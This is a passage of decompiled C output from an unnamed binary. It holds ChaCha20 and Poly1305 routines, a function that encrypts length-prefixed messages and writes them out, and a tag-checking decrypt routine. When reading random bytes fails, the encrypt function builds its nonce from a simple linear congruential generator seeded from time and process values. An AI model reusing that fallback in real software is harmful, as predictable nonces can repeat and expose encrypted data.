      local_c4 = uVar10;
      local_c0 = uVar8;
      do {
        local_c4 = local_c4 ^ uVar23 + local_cc;
        local_40 = local_40 + (local_c4 >> 0x10 | local_c4 << 0x10);
        local_34 = local_34 ^ uVar25 + local_54;
        local_2c = local_2c ^ local_4c + uVar17;
        uVar19 = uVar19 ^ uVar26 + local_58;
        local_44 = local_44 + (local_34 >> 0x10 | local_34 << 0x10);
        local_c0 = local_c0 + (local_2c >> 0x10 | local_2c << 0x10);
        local_c8 = local_c8 + (uVar19 >> 0x10 | uVar19 << 0x10);
        uVar14 = local_54 ^ local_44;
        uVar27 = local_4c ^ local_c0;
        uVar16 = local_c8 ^ local_58;
        uVar26 = uVar26 + local_58 + (uVar14 >> 0x14 | uVar14 << 0xc);
        uVar23 = uVar23 + local_cc + (uVar27 >> 0x14 | uVar27 << 0xc);
        uVar21 = uVar26 ^ (local_2c >> 0x10 | local_2c << 0x10);
        uVar17 = local_4c + uVar17 + (uVar16 >> 0x14 | uVar16 << 0xc);
        uVar18 = uVar23 ^ (local_34 >> 0x10 | local_34 << 0x10);
        local_cc = local_40 ^ local_cc;
        uVar22 = uVar17 ^ (local_c4 >> 0x10 | local_c4 << 0x10);
        uVar25 = uVar25 + local_54 + (local_cc >> 0x14 | local_cc << 0xc);
        local_c8 = local_c8 + (uVar18 >> 0x10 | uVar18 << 0x10);
        local_44 = local_44 + (uVar22 >> 0x10 | uVar22 << 0x10);
        uVar20 = uVar25 ^ (uVar19 >> 0x10 | uVar19 << 0x10);
        uVar19 = local_c8 ^ (uVar14 >> 0x14 | uVar14 << 0xc);
        local_c0 = local_c0 + (uVar20 >> 0x10 | uVar20 << 0x10);
        uVar24 = local_c0 ^ (uVar16 >> 0x14 | uVar16 << 0xc);
        uVar14 = local_44 ^ (local_cc >> 0x14 | local_cc << 0xc);
        uVar26 = uVar26 + (uVar24 >> 0x14 | uVar24 << 0xc);
        uVar25 = uVar25 + (uVar19 >> 0x14 | uVar19 << 0xc);
        local_40 = local_40 + (uVar21 >> 0x10 | uVar21 << 0x10);
        uVar28 = local_40 ^ (uVar27 >> 0x14 | uVar27 << 0xc);
        uVar23 = uVar23 + (uVar14 >> 0x14 | uVar14 << 0xc);
        uVar17 = uVar17 + (uVar28 >> 0x14 | uVar28 << 0xc);
        uVar22 = uVar23 ^ (uVar22 >> 0x10 | uVar22 << 0x10);
        uVar27 = uVar17 ^ (uVar21 >> 0x10 | uVar21 << 0x10);
        uVar16 = uVar25 ^ (uVar18 >> 0x10 | uVar18 << 0x10);
        local_44 = local_44 + (uVar16 >> 0x18 | uVar16 << 8);
        uVar21 = uVar26 ^ (uVar20 >> 0x10 | uVar20 << 0x10);
        local_c8 = local_c8 + (uVar21 >> 0x18 | uVar21 << 8);
        local_c0 = local_c0 + (uVar27 >> 0x18 | uVar27 << 8);
        local_40 = local_40 + (uVar22 >> 0x18 | uVar22 << 8);
        uVar29 = local_c8 ^ (uVar24 >> 0x14 | uVar24 << 0xc);
        uVar17 = uVar17 + (uVar29 >> 0x19 | uVar29 << 7);
        uVar19 = local_44 ^ (uVar19 >> 0x14 | uVar19 << 0xc);
        uVar24 = local_c0 ^ (uVar28 >> 0x14 | uVar28 << 0xc);
        uVar23 = uVar23 + (uVar24 >> 0x19 | uVar24 << 7);
        uVar20 = uVar23 ^ (uVar16 >> 0x18 | uVar16 << 8);
        local_c8 = local_c8 + (uVar20 >> 0x18 | uVar20 << 8);
        uVar18 = local_40 ^ (uVar14 >> 0x14 | uVar14 << 0xc);
        uVar28 = uVar17 ^ (uVar22 >> 0x18 | uVar22 << 8);
        uVar25 = uVar25 + (uVar18 >> 0x19 | uVar18 << 7);
        local_44 = local_44 + (uVar28 >> 0x18 | uVar28 << 8);
        uVar21 = uVar25 ^ (uVar21 >> 0x18 | uVar21 << 8);
        local_c0 = local_c0 + (uVar21 >> 0x18 | uVar21 << 8);
        uVar26 = uVar26 + (uVar19 >> 0x19 | uVar19 << 7);
        uVar16 = local_c8 ^ (uVar19 >> 0x19 | uVar19 << 7);
        uVar22 = uVar26 ^ (uVar27 >> 0x18 | uVar27 << 8);
        uVar14 = local_c0 ^ (uVar29 >> 0x19 | uVar29 << 7);
        local_40 = local_40 + (uVar22 >> 0x18 | uVar22 << 8);
        local_b8 = local_b8 + -1;
        uVar19 = local_44 ^ (uVar18 >> 0x19 | uVar18 << 7);
        local_cc = uVar19 >> 0x19 | uVar19 << 7;
        uVar18 = local_40 ^ (uVar24 >> 0x19 | uVar24 << 7);
        local_c4 = uVar28 >> 0x18 | uVar28 << 8;
        local_2c = uVar22 >> 0x18 | uVar22 << 8;
        uVar19 = uVar21 >> 0x18 | uVar21 << 8;
        local_34 = uVar20 >> 0x18 | uVar20 << 8;
        local_54 = uVar16 >> 0x19 | uVar16 << 7;
        local_4c = uVar18 >> 0x19 | uVar18 << 7;
        local_58 = uVar14 >> 0x19 | uVar14 << 7;
      } while (local_b8 != 0);
      local_58 = uVar1 + local_58;
      local_54 = uVar2 + local_54;
      local_50 = uVar3 + local_cc;
      local_4c = uVar4 + local_4c;
      local_48 = uVar5 + local_c8;
      local_44 = uVar6 + local_44;
      local_40 = uVar7 + local_40;
      local_3c = uVar8 + local_c0;
      local_34 = uVar9 + local_34;
      local_30 = uVar10 + local_c4;
      local_2c = uVar11 + local_2c;
      local_68 = uVar26 + 0x61707865;
      local_64 = uVar25 + 0x3320646e;
      local_60 = uVar23 + 0x79622d32;
      local_5c = uVar17 + 0x6b206574;
      uVar14 = param_5 - local_ac;
      local_38 = uVar19 + local_b0;
      uVar16 = param_4 + local_ac;
      pbVar30 = (byte *)(param_3 + local_ac);
      if (0x3f < uVar14) {
        uVar14 = 0x40;
      }
      if (uVar14 - 1 < 4 ||
          ((((uint)pbVar30 | uVar16) & 3) != 0 || uVar16 - (param_3 + local_ac + 1) < 3)) {
        pbVar15 = (byte *)(param_4 + (local_ac - 1));
        pbVar13 = (byte *)&local_68;
        pbVar32 = pbVar30;
        do {
          pbVar31 = pbVar32 + 1;
          pbVar15 = pbVar15 + 1;
          *pbVar15 = *pbVar32 ^ *pbVar13;
          pbVar13 = pbVar13 + 1;
          pbVar32 = pbVar31;
        } while (pbVar31 != pbVar30 + uVar14);
      }
      else {
        *(uint *)(param_4 + local_ac) = uVar26 + 0x61707865 ^ *(uint *)(param_3 + local_ac);
        uVar26 = uVar14 >> 2;
        if (((((uVar26 == 1) ||
              (*(uint *)(uVar16 + 4) = uVar25 + 0x3320646e ^ *(uint *)(pbVar30 + 4), uVar26 == 2))
             || (*(uint *)(uVar16 + 8) = uVar23 + 0x79622d32 ^ *(uint *)(pbVar30 + 8), uVar26 == 3))
            || (((*(uint *)(uVar16 + 0xc) = uVar17 + 0x6b206574 ^ *(uint *)(pbVar30 + 0xc),
                 uVar26 == 4 ||
                 (*(uint *)(uVar16 + 0x10) = local_58 ^ *(uint *)(pbVar30 + 0x10), uVar26 == 5)) ||
                ((*(uint *)(uVar16 + 0x14) = local_54 ^ *(uint *)(pbVar30 + 0x14), uVar26 == 6 ||
                 ((*(uint *)(uVar16 + 0x18) = local_50 ^ *(uint *)(pbVar30 + 0x18), uVar26 == 7 ||
                  (*(uint *)(uVar16 + 0x1c) = local_4c ^ *(uint *)(pbVar30 + 0x1c), uVar26 == 8)))))
                ))) ||
           ((*(uint *)(uVar16 + 0x20) = local_48 ^ *(uint *)(pbVar30 + 0x20), uVar26 == 9 ||
            (((((*(uint *)(uVar16 + 0x24) = local_44 ^ *(uint *)(pbVar30 + 0x24), uVar26 == 10 ||
                (*(uint *)(uVar16 + 0x28) = local_40 ^ *(uint *)(pbVar30 + 0x28), uVar26 == 0xb)) ||
               (*(uint *)(uVar16 + 0x2c) = local_3c ^ *(uint *)(pbVar30 + 0x2c), uVar26 == 0xc)) ||
              ((*(uint *)(uVar16 + 0x30) = uVar19 + local_b0 ^ *(uint *)(pbVar30 + 0x30),
               uVar26 == 0xd ||
               (*(uint *)(uVar16 + 0x34) = local_34 ^ *(uint *)(pbVar30 + 0x34), uVar26 == 0xe))))
             || (*(uint *)(uVar16 + 0x38) = local_30 ^ *(uint *)(pbVar30 + 0x38), uVar26 != 0x10))))
           )) {
          uVar19 = uVar14 & 0xfffffffc;
          if (uVar14 != uVar19) {
            *(byte *)(param_4 + uVar19 + local_ac) =
                 *(byte *)(param_3 + uVar19 + local_ac) ^ *(byte *)((int)&local_68 + uVar19);
            if (uVar19 + 1 < uVar14) {
              iVar12 = uVar19 + 1 + local_ac;
              *(byte *)(param_4 + iVar12) =
                   *(byte *)(param_3 + iVar12) ^ *(byte *)((int)&local_68 + uVar19 + 1);
              if (uVar19 + 2 < uVar14) {
                iVar12 = uVar19 + 2 + local_ac;
                *(byte *)(param_4 + iVar12) =
                     *(byte *)(param_3 + iVar12) ^ *(byte *)((int)&local_68 + uVar19 + 2);
              }
            }
          }
        }
        else {
          *(uint *)(uVar16 + 0x3c) = local_2c ^ *(uint *)(pbVar30 + 0x3c);
        }
      }
      local_ac = local_ac + uVar14;
      local_b0 = local_b0 + 1;
    } while (local_ac < param_5);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001bb34 @ 0001bb34
// ---------------------------------------------------------

void FUN_0001bb34(uint *param_1,uint *param_2)

{
  ulonglong uVar1;
  uint uVar2;
  ulonglong uVar3;
  ulonglong uVar4;
  longlong lVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  
  uVar6 = param_1[9] + (param_2[3] >> 8) + 0x1000000;
  uVar7 = param_1[3] * 5;
  uVar10 = (*param_2 & 0x3ffffff) + param_1[5];
  uVar8 = ((param_2[1] & 0xfffff) << 6 | *param_2 >> 0x1a) + param_1[6];
  uVar2 = param_1[4] * 5;
  uVar11 = (((uint3)param_2[3] & 0xff) << 0x12 | param_2[2] >> 0xe) + param_1[8];
  uVar9 = (((uint3)param_2[2] & 0x3fff) << 0xc | param_2[1] >> 0x14) + param_1[7];
  uVar1 = (ulonglong)uVar7 * (ulonglong)uVar9 +
          (ulonglong)(param_1[2] * 5) * (ulonglong)uVar11 +
          (ulonglong)uVar2 * (ulonglong)uVar8 +
          (ulonglong)*param_1 * (ulonglong)uVar10 + (ulonglong)uVar6 * (ulonglong)(param_1[1] * 5);
  uVar3 = (ulonglong)uVar9 * (ulonglong)uVar2 +
          (ulonglong)uVar7 * (ulonglong)uVar11 +
          (ulonglong)uVar8 * (ulonglong)*param_1 +
          (ulonglong)param_1[1] * (ulonglong)uVar10 + (ulonglong)uVar6 * (ulonglong)(param_1[2] * 5)
          + (uVar1 >> 0x20);
  uVar4 = (ulonglong)uVar9 * (ulonglong)*param_1 +
          (ulonglong)uVar11 * (ulonglong)uVar2 +
          (ulonglong)param_1[1] * (ulonglong)uVar8 +
          (ulonglong)param_1[2] * (ulonglong)uVar10 + (ulonglong)uVar6 * (ulonglong)uVar7 +
          (uVar3 >> 0x20);
  param_1[7] = (uint)uVar4;
  uVar4 = (ulonglong)param_1[1] * (ulonglong)uVar9 +
          (ulonglong)uVar11 * (ulonglong)*param_1 +
          (ulonglong)param_1[2] * (ulonglong)uVar8 +
          (ulonglong)param_1[3] * (ulonglong)uVar10 + (ulonglong)uVar6 * (ulonglong)uVar2 +
          (uVar4 >> 0x20);
  lVar5 = (ulonglong)param_1[2] * (ulonglong)uVar9 +
          (ulonglong)param_1[1] * (ulonglong)uVar11 +
          (ulonglong)param_1[3] * (ulonglong)uVar8 +
          (ulonglong)param_1[4] * (ulonglong)uVar10 + (ulonglong)uVar6 * (ulonglong)*param_1 +
          (uVar4 >> 0x20);
  uVar7 = (int)((ulonglong)lVar5 >> 0x20) * 5 + (int)uVar3;
  param_1[8] = (uint)uVar4;
  param_1[5] = (int)uVar1 + (uVar7 >> 0x1a);
  param_1[6] = uVar7 & 0x3ffffff;
  param_1[9] = (uint)lVar5;
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001bd08 @ 0001bd08
// ---------------------------------------------------------

void FUN_0001bd08(uint *param_1,uint *param_2,uint param_3)

{
  ulonglong uVar1;
  uint uVar2;
  uint uVar3;
  ulonglong uVar4;
  ulonglong uVar5;
  longlong lVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint *puVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  uint local_54;
  uint local_30;
  uint *local_2c;
  
  uVar12 = param_1[0xe];
  if (uVar12 == 0) {
    local_30 = param_3 & 0xfffffff0;
    uVar12 = 0;
    local_54 = param_3;
    local_2c = param_2;
    if (local_30 != 0) goto LAB_0001bdb8;
LAB_0001bd38:
    local_54 = local_54 - local_30;
  }
  else {
    local_54 = 0x10 - uVar12;
    if (param_3 <= 0x10 - uVar12) {
      local_54 = param_3;
    }
    FUN_0004a5cc((int)(param_1 + 0xf) + uVar12,param_2,local_54);
    uVar12 = local_54 + param_1[0xe];
    param_1[0xe] = uVar12;
    if (uVar12 < 0x10) {
      return;
    }
    local_2c = (uint *)((int)param_2 + local_54);
    local_54 = param_3 - local_54;
    FUN_0001bb34(param_1,param_1 + 0xf);
    local_30 = local_54 & 0xfffffff0;
    if (local_30 == 0) goto LAB_0001bd38;
LAB_0001bdb8:
    uVar9 = param_1[1];
    uVar16 = param_1[2];
    uVar14 = param_1[3];
    uVar2 = uVar14 * 5;
    uVar3 = param_1[4] * 5;
    uVar15 = *param_1;
    uVar7 = param_1[5];
    uVar8 = param_1[6];
    uVar11 = param_1[7];
    uVar18 = param_1[8];
    uVar10 = param_1[9];
    if (local_30 < 0x10) {
      local_54 = local_54 - local_30;
      FUN_0004a5cc((int)param_1 + uVar12 + 0x3c,local_2c,local_30);
      param_1[0xe] = param_1[0xe] + local_30;
      goto LAB_0001c000;
    }
    puVar13 = local_2c;
    do {
      uVar7 = (*puVar13 & 0x3ffffff) + uVar7;
      uVar10 = uVar10 + (puVar13[3] >> 8) + 0x1000000;
      uVar12 = (((uint3)puVar13[3] & 0xff) << 0x12 | puVar13[2] >> 0xe) + uVar18;
      uVar8 = ((puVar13[1] & 0xfffff) << 6 | *puVar13 >> 0x1a) + uVar8;
      uVar17 = (((uint3)puVar13[2] & 0x3fff) << 0xc | puVar13[1] >> 0x14) + uVar11;
      uVar1 = (ulonglong)uVar2 * (ulonglong)uVar17 +
              (ulonglong)(uVar16 * 5) * (ulonglong)uVar12 +
              (ulonglong)uVar3 * (ulonglong)uVar8 +
              (ulonglong)uVar15 * (ulonglong)uVar7 + (ulonglong)(uVar9 * 5) * (ulonglong)uVar10;
      puVar13 = puVar13 + 4;
      uVar4 = (ulonglong)uVar3 * (ulonglong)uVar17 +
              (ulonglong)uVar2 * (ulonglong)uVar12 +
              (ulonglong)uVar15 * (ulonglong)uVar8 +
              (ulonglong)uVar9 * (ulonglong)uVar7 + (ulonglong)(uVar16 * 5) * (ulonglong)uVar10 +
              (uVar1 >> 0x20);
      uVar5 = (ulonglong)uVar15 * (ulonglong)uVar17 +
              (ulonglong)uVar3 * (ulonglong)uVar12 +
              (ulonglong)uVar9 * (ulonglong)uVar8 +
              (ulonglong)uVar16 * (ulonglong)uVar7 + (ulonglong)uVar2 * (ulonglong)uVar10 +
              (uVar4 >> 0x20);
      uVar11 = (uint)uVar5;
      uVar5 = (ulonglong)uVar9 * (ulonglong)uVar17 +
              (ulonglong)uVar15 * (ulonglong)uVar12 +
              (ulonglong)uVar16 * (ulonglong)uVar8 +
              (ulonglong)uVar14 * (ulonglong)uVar7 + (ulonglong)uVar3 * (ulonglong)uVar10 +
              (uVar5 >> 0x20);
      uVar18 = (uint)uVar5;
      lVar6 = (ulonglong)uVar16 * (ulonglong)uVar17 +
              (ulonglong)uVar9 * (ulonglong)uVar12 +
              (ulonglong)uVar14 * (ulonglong)uVar8 +
              (ulonglong)param_1[4] * (ulonglong)uVar7 + (ulonglong)uVar15 * (ulonglong)uVar10 +
              (uVar5 >> 0x20);
      uVar10 = (uint)lVar6;
      uVar8 = (int)((ulonglong)lVar6 >> 0x20) * 5 + (int)uVar4;
      uVar7 = (int)uVar1 + (uVar8 >> 0x1a);
      uVar8 = uVar8 & 0x3ffffff;
    } while ((uint *)((int)local_2c + local_30) != puVar13);
    param_1[7] = uVar11;
    param_1[5] = uVar7;
    param_1[6] = uVar8;
    param_1[8] = uVar18;
    param_1[9] = uVar10;
    local_54 = local_54 - local_30;
  }
  if (local_54 == 0) {
    return;
  }
LAB_0001c000:
  FUN_0004a5cc(param_1 + 0xf,(int)local_2c + local_30,local_54);
  param_1[0xe] = local_54;
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001c058 @ 0001c058
// ---------------------------------------------------------

void FUN_0001c058(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                 undefined1 *param_5)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  undefined4 local_c4;
  undefined4 local_c0;
  undefined4 local_bc;
  undefined4 local_b8;
  uint local_b4;
  byte local_b0;
  byte local_af;
  byte local_ae;
  byte local_ad;
  byte local_ac;
  byte local_ab;
  byte local_aa;
  byte local_a9;
  byte local_a8;
  byte local_a7;
  byte local_a6;
  byte local_a5;
  uint local_a4;
  uint local_a0;
  uint local_9c;
  int local_98;
  undefined4 local_94;
  undefined4 local_90;
  undefined4 local_8c;
  undefined4 local_88;
  undefined4 local_84;
  undefined4 local_80;
  undefined4 local_7c;
  undefined4 local_78;
  uint local_74 [4];
  uint local_64;
  int local_60;
  uint local_5c;
  int local_58;
  int local_54;
  int local_50;
  uint local_4c;
  uint local_48;
  uint local_44;
  int local_40;
  int local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  local_94 = 0;
  local_90 = 0;
  local_8c = 0;
  local_88 = 0;
  local_84 = 0;
  local_80 = 0;
  local_7c = 0;
  local_78 = 0;
  FUN_0001b358(param_1,param_2,&local_94,&local_b4,0x20);
  local_50 = 0;
  local_54 = 0;
  local_58 = 0;
  local_74[0] = local_b4 & 0x3ffffff;
  local_5c = 0;
  local_74[1] = DAT_0001c3a0 &
                ((uint)local_af << 0x10 | (uint)local_b0 << 8 | local_b4 >> 0x18 |
                (uint)local_ae << 0x18) >> 2;
  local_60 = 0;
  local_74[2] = DAT_0001c3a4 &
                ((uint)local_ac << 0x10 | (uint)local_ad << 8 | (uint)local_ae |
                (uint)local_ab << 0x18) >> 4;
  local_74[3] = DAT_0001c3a8 &
                ((uint)local_a9 << 0x10 | (uint)local_aa << 8 | (uint)local_ab |
                (uint)local_a8 << 0x18) >> 6;
  local_64 = DAT_0001c3ac &
             ((uint)local_a6 << 0x10 | (uint)local_a7 << 8 | (uint)local_a5 << 0x18) >> 8;
  local_48 = local_a0;
  local_44 = local_9c;
  local_40 = local_98;
  local_4c = local_a4;
  local_3c = 0;
  local_38 = 0;
  local_34 = 0;
  local_30 = 0;
  local_2c = 0;
  FUN_0001bd08(local_74,param_3,param_4);
  local_c4 = 0;
  local_c0 = 0;
  local_b8 = 0;
  local_bc = param_4;
  FUN_0001bd08(local_74,&local_c4,0x10);
  iVar3 = local_3c;
  if (local_3c != 0) {
    uVar6 = local_3c + 1;
    *(undefined1 *)((int)&local_38 + local_3c) = 1;
    if (uVar6 < 0x10) {
      FUN_0004acb0((int)local_74 + iVar3 + 0x3d,0,0xf - iVar3);
    }
    FUN_0001bb34(local_74,&local_38);
  }
  uVar11 = local_58 + (local_5c >> 0x1a);
  uVar9 = local_54 + (uVar11 >> 0x1a);
  uVar10 = local_50 + (uVar9 >> 0x1a);
  uVar7 = (uVar10 >> 0x1a) * 5 + local_60;
  uVar14 = (local_5c & 0x3ffffff) + (uVar7 >> 0x1a);
  uVar7 = uVar7 & 0x3ffffff;
  uVar13 = uVar7 + 5;
  uVar6 = uVar14 + (uVar13 >> 0x1a);
  uVar11 = uVar11 & 0x3ffffff;
  uVar2 = uVar11 + (uVar6 >> 0x1a);
  uVar9 = uVar9 & 0x3ffffff;
  uVar5 = uVar9 + (uVar2 >> 0x1a);
  uVar12 = (uVar10 | 0xfc000000) + (uVar5 >> 0x1a);
  uVar1 = (int)uVar12 >> 0x1f;
  uVar4 = 0xffffffff - uVar1;
  uVar6 = uVar6 & uVar4 & 0x3ffffff | uVar14 & uVar1;
  uVar11 = uVar2 & uVar4 & 0x3ffffff | uVar11 & uVar1;
  uVar9 = uVar5 & uVar4 & 0x3ffffff | uVar9 & uVar1;
  uVar7 = uVar13 & uVar4 & 0x3ffffff | uVar7 & uVar1 | uVar6 << 0x1a;
  uVar6 = uVar6 >> 6;
  iVar16 = uVar7 + local_4c;
  uVar2 = uVar11 >> 0xc;
  uVar5 = uVar6 | uVar11 << 0x14;
  uVar6 = uVar6 + CARRY4(uVar7,local_4c);
  uVar7 = uVar5 + local_48;
  uVar11 = uVar9 >> 0x12;
  uVar9 = uVar2 | uVar9 << 0xe;
  uVar13 = uVar9 + local_44;
  iVar3 = uVar6 + uVar7;
  uVar6 = uVar2 + CARRY4(uVar5,local_48) + (uint)CARRY4(uVar6,uVar7);
  iVar8 = uVar6 + uVar13;
  param_5[1] = (char)((uint)iVar16 >> 8);
  iVar15 = uVar11 + CARRY4(uVar9,local_44) +
           (uVar11 | (uVar4 & uVar12 | uVar10 & 0x3ffffff & uVar1) << 8) + local_40 +
           (uint)CARRY4(uVar6,uVar13);
  param_5[2] = (char)((uint)iVar16 >> 0x10);
  param_5[3] = (char)((uint)iVar16 >> 0x18);
  param_5[5] = (char)((uint)iVar3 >> 8);
  param_5[8] = (char)iVar8;
  param_5[6] = (char)((uint)iVar3 >> 0x10);
  param_5[7] = (char)((uint)iVar3 >> 0x18);
  param_5[9] = (char)((uint)iVar8 >> 8);
  param_5[10] = (char)((uint)iVar8 >> 0x10);
  param_5[0xb] = (char)((uint)iVar8 >> 0x18);
  *param_5 = (char)iVar16;
  param_5[4] = (char)iVar3;
  param_5[0xc] = (char)iVar15;
  param_5[0xd] = (char)((uint)iVar15 >> 8);
  param_5[0xe] = (char)((uint)iVar15 >> 0x10);
  param_5[0xf] = (char)((uint)iVar15 >> 0x18);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001c3b0 @ 0001c3b0
// ---------------------------------------------------------

undefined4 FUN_0001c3b0(undefined4 param_1,undefined4 param_2,uint param_3)

{
  ushort *puVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  int *piVar5;
  uint uVar6;
  uint uVar7;
  undefined4 uVar8;
  uint uVar9;
  uint local_54;
  uint local_50;
  uint local_4c;
  undefined1 auStack_48 [36];
  
  if (0xffff < param_3) {
    return 0xffffffff;
  }
  uVar9 = param_3 + 0x1e;
  puVar1 = (ushort *)thunk_FUN_000459e4(uVar9);
  if (puVar1 == (ushort *)0x0) {
    return 0xffffffff;
  }
  FUN_0001b25c(auStack_48);
  iVar2 = FUN_00043e78(DAT_0001c628 + 0x1c3fc,0);
  if (-1 < iVar2) {
    iVar3 = FUN_0004d998(iVar2,&local_54,0xc);
    FUN_0004d814(iVar2);
    if (iVar3 == 0xc) goto LAB_0001c544;
  }
  uVar4 = FUN_0004d7e4(0);
  iVar2 = FUN_0004d8b4();
  iVar2 = DAT_0001c62c * (uVar4 ^ (uint)&local_54 ^ iVar2 << 8) + 0x3039;
  uVar6 = DAT_0001c62c * iVar2 + 0x3039;
  uVar7 = DAT_0001c62c * uVar6 + 0x3039;
  uVar4 = DAT_0001c62c * uVar7 + 0x3039;
  local_54 = uVar7 & 0xff0000 | uVar6 >> 8 & 0xff00 | (uint)(iVar2 * 0x100) >> 0x18 |
             (uVar4 >> 0x10) << 0x18;
  iVar2 = DAT_0001c62c * uVar4 + 0x3039;
  uVar6 = DAT_0001c62c * iVar2 + 0x3039;
  uVar7 = DAT_0001c62c * uVar6 + 0x3039;
  uVar4 = DAT_0001c62c * uVar7 + 0x3039;
  local_50 = uVar7 & 0xff0000 | uVar6 >> 8 & 0xff00 | (uint)(iVar2 * 0x100) >> 0x18 |
             (uVar4 >> 0x10) << 0x18;
  iVar2 = DAT_0001c62c * uVar4 + 0x3039;
  uVar4 = DAT_0001c62c * iVar2 + 0x3039;
  uVar6 = DAT_0001c62c * uVar4 + 0x3039;
  local_4c = uVar6 & 0xff0000 | uVar4 >> 8 & 0xff00 | (uint)(iVar2 * 0x100) >> 0x18 |
             (uVar6 * DAT_0001c62c + 0x3039 >> 0x10) << 0x18;
LAB_0001c544:
  *puVar1 = (ushort)(byte)(param_3 >> 8) | (ushort)(param_3 << 8);
  FUN_0004a5cc(puVar1 + 1,&local_54,0xc);
  FUN_0001b358(auStack_48,&local_54,param_2,puVar1 + 7,param_3);
  FUN_0001c058(auStack_48,&local_54,puVar1 + 7,param_3,(int)puVar1 + param_3 + 0xe);
  uVar8 = DAT_0001c630;
  if (uVar9 != 0) {
    uVar4 = 0;
    do {
      while (iVar2 = FUN_00048c0c(param_1,(int)puVar1 + uVar4,uVar9 - uVar4,0x4000), iVar2 < 1) {
        piVar5 = (int *)FUN_00043ca4();
        if (*piVar5 != 4 && *piVar5 != 0xb) {
          uVar8 = 0xffffffff;
          goto LAB_0001c604;
        }
        FUN_0004db14(uVar8);
        if (uVar9 <= uVar4) goto LAB_0001c600;
      }
      uVar4 = uVar4 + iVar2;
    } while (uVar4 < uVar9);
  }
LAB_0001c600:
  uVar8 = 0;
LAB_0001c604:
  thunk_FUN_00044ac8(puVar1);
  return uVar8;
}

// ---------------------------------------------------------
// Function: FUN_0001c634 @ 0001c634
// ---------------------------------------------------------

undefined4 FUN_0001c634(ushort *param_1,uint param_2,undefined4 param_3,uint *param_4)

{
  uint uVar1;
  undefined4 uVar2;
  ushort *puVar3;
  int iVar4;
  uint uVar5;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined1 auStack_38 [32];
  
  if (param_2 < 0x1e) {
    return 0xffffffff;
  }
  uVar1 = (uint)(*param_1 >> 8) | (*param_1 & 0xff) << 8;
  if ((uVar1 + 0x1e <= param_2) && (uVar1 <= *param_4)) {
    uVar2 = FUN_0001b25c();
    puVar3 = param_1 + 7;
    FUN_0001c058(uVar2,param_1 + 1,puVar3,uVar1,&local_48);
    iVar4 = uVar1 + 0xe;
    uVar5 = (int)param_1 + iVar4;
    if ((uVar5 & 3) == 0) {
      uVar5 = local_48 ^ *(uint *)((int)param_1 + iVar4) | local_44 ^ *(uint *)(uVar5 + 4) |
              *(uint *)(uVar5 + 8) ^ local_40 | *(uint *)(uVar5 + 0xc) ^ local_3c;
      uVar5 = (uVar5 | uVar5 >> 8 | uVar5 >> 0x10) & 0xff | uVar5 >> 0x18;
    }
    else {
      uVar5 = (uint)(byte)(*(byte *)((int)puVar3 + uVar1 + 1) ^ local_48._1_1_ |
                           (byte)local_48 ^ *(byte *)((int)param_1 + iVar4) |
                           *(byte *)((int)puVar3 + uVar1 + 2) ^ local_48._2_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 3) ^ local_48._3_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 4) ^ (byte)local_44 |
                           *(byte *)((int)puVar3 + uVar1 + 5) ^ local_44._1_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 6) ^ local_44._2_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 7) ^ local_44._3_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 8) ^ (byte)local_40 |
                           *(byte *)((int)puVar3 + uVar1 + 9) ^ local_40._1_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 10) ^ local_40._2_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 0xb) ^ local_40._3_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 0xc) ^ (byte)local_3c |
                           *(byte *)((int)puVar3 + uVar1 + 0xd) ^ local_3c._1_1_ |
                           *(byte *)((int)puVar3 + iVar4) ^ local_3c._2_1_ |
                          local_3c._3_1_ ^ *(byte *)((int)puVar3 + uVar1 + 0xf));
    }
    if (uVar5 == 0) {
      FUN_0001b358(auStack_38,param_1 + 1,puVar3,param_3,uVar1);
      *param_4 = uVar1;
      return 0;
    }
  }
  return 0xffffffff;
}

// ---------------------------------------------------------
// Function: FUN_0001c854 @ 0001c854
// ---------------------------------------------------------

undefined4 FUN_0001c854(ushort *param_1,uint param_2,int param_3,uint param_4)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined1 auStack_38 [32];
  
  if (param_2 < 0x12) {
    return 0xffffffff;
  }
  uVar2 = (uint)(*param_1 >> 8);
  uVar1 = (uint)*param_1 << 8;
  uVar3 = uVar2 | uVar1 & 0xffff;
  if ((uVar3 + 0x12 <= param_2) && (uVar3 + 1 <= param_4)) {
    FUN_0001b25c();
    local_54 = 0;
    local_50 = 0;
    local_4c = 0;
    FUN_0001c058();
    iVar4 = uVar3 + 2;
    uVar5 = (int)param_1 + iVar4;
    if ((uVar5 & 3) == 0) {
      uVar5 = local_48 ^ *(uint *)((int)param_1 + iVar4) | local_44 ^ *(uint *)(uVar5 + 4) |
              local_40 ^ *(uint *)(uVar5 + 8) | local_3c ^ *(uint *)(uVar5 + 0xc);
      uVar5 = (uVar5 | uVar5 >> 8 | uVar5 >> 0x10) & 0xff | uVar5 >> 0x18;
    }
    else {
